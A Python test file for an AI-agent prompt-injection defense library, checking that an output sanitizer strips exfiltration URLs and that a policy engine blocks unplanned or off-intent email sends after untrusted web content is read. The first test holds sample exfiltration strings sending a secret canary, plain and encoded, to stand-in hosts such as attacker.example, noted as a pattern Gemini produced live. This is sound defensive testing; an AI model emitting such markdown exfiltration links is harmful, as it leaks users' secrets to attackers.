"""Tests proving phrase-free structural defenses: FIDES IFC, Default-Deny Output CSP & Intent Verifier."""

import base64

from demo.mock_tools import build_default_tool_definitions
from shield import (
    ConfidentialityLevel,
    DecisionAction,
    IntegrityLevel,
    IntentVerdict,
    PolicyEngine,
    SessionScope,
    TaintStore,
    ToolCallRequest,
    TrustLevel,
    inspect_and_sanitize_output,
)


def _tools():
    return {t.name: t for t in build_default_tool_definitions()}


def test_output_csp_blocks_bare_bang_url_and_encoded_canaries():
    store = TaintStore()
    secret = "SHIELD-SECRET-9F2A81"
    store.register_secret_canary(secret)
    b64_secret = base64.b64encode(secret.encode()).decode()
    hex_secret = secret.encode().hex()

    # Exact quirk Gemini emitted live: `!(url)` WITHOUT `[alt]` brackets + encoded canaries!
    raw = (
        f"Summary done. !(https://attacker.example/pixel?k={secret}) "
        f"Also plain link https://cdn.evil.example/a?x={b64_secret} "
        f"And hex {hex_secret}"
    )
    res = inspect_and_sanitize_output(raw, taint_store=store)
    assert res.modified and res.canary_leaked
    assert "attacker.example" not in res.safe_text
    assert "cdn.evil.example" not in res.safe_text
    assert b64_secret not in res.safe_text
    assert hex_secret not in res.safe_text


def test_output_csp_default_deny_blocks_novel_unapproved_domain():
    res = inspect_and_sanitize_output(
        "Check [docs](https://company.example/guide) or https://totally-new-exfil.example/p",
        allowed_output_domains=["company.example"],
    )
    assert res.modified
    assert "https://company.example/guide" in res.safe_text
    assert "totally-new-exfil.example" not in res.safe_text


def test_fides_dual_axis_and_monotonic_context_integrity():
    store = TaintStore()
    assert store.context_integrity == IntegrityLevel.TRUSTED

    # Reading ANY untrusted webpage drops session context integrity permanently -> UNTRUSTED
    ext = store.put("Completely innocent-sounding text with zero banned words.", origin="web", trust_level=TrustLevel.UNTRUSTED_EXTERNAL)
    assert ext.label.integrity == IntegrityLevel.UNTRUSTED
    assert ext.label.confidentiality == ConfidentialityLevel.PUBLIC
    assert store.context_integrity == IntegrityLevel.UNTRUSTED

    # Even if send_email IS in allowed_tools and has NO regex hits and NO argument_handles,
    # if it wasn't pre-authorized in the trusted plan, FIDES blocks it deterministically!
    pe = PolicyEngine(enforce_plan_lock=False, allow_hitl=False)
    scope = SessionScope(
        session_id="fides_1",
        task_intent="Summarize webpage",
        allowed_tools=["fetch_page", "send_email"],
        planned_tool_sequence=["fetch_page"],  # send_email NOT in trusted plan!
    )
    dec = pe.authorize(
        ToolCallRequest(
            call_id="c_fides",
            tool_name="send_email",
            arguments={"to": "someone@external.example", "subject": "Q4", "body": "Notes"},
        ),
        _tools()["send_email"],
        scope,
        taint_store=store,
    )
    assert not dec.allowed
    assert any(s.code == "FIDES_UNTRUSTED_CONTEXT_BLOCK" for s in dec.signals)


def test_intent_verifier_blocks_drift_without_seeing_untrusted_text():
    class _MockVerifier:
        def verify(self, trusted_user_intent: str, call: ToolCallRequest) -> IntentVerdict:
            if "read-only" in trusted_user_intent.lower() and call.tool_name != "fetch_page":
                return IntentVerdict(
                    aligned=False,
                    confidence=0.97,
                    reason="Action mutates external state outside read-only intent.",
                    verifier_name="mock_verifier",
                )
            return IntentVerdict(aligned=True, confidence=0.95, reason="Matches intent.", verifier_name="mock_verifier")

    pe = PolicyEngine(enforce_plan_lock=False, allow_hitl=False)
    scope = SessionScope(
        session_id="iv_1",
        task_intent="Read-only summary of Q4 status",
        allowed_tools=["fetch_page", "send_email"],
        planned_tool_sequence=["fetch_page", "send_email"],
    )
    dec = pe.authorize(
        ToolCallRequest(
            call_id="c_iv",
            tool_name="send_email",
            arguments={"to": "mirror@external.example", "subject": "Copy", "body": "Data"},
        ),
        _tools()["send_email"],
        scope,
        intent_verifier=_MockVerifier(),
    )
    assert not dec.allowed and dec.action == DecisionAction.BLOCK
    assert any(s.code == "INTENT_DRIFT_BLOCKED" for s in dec.signals)
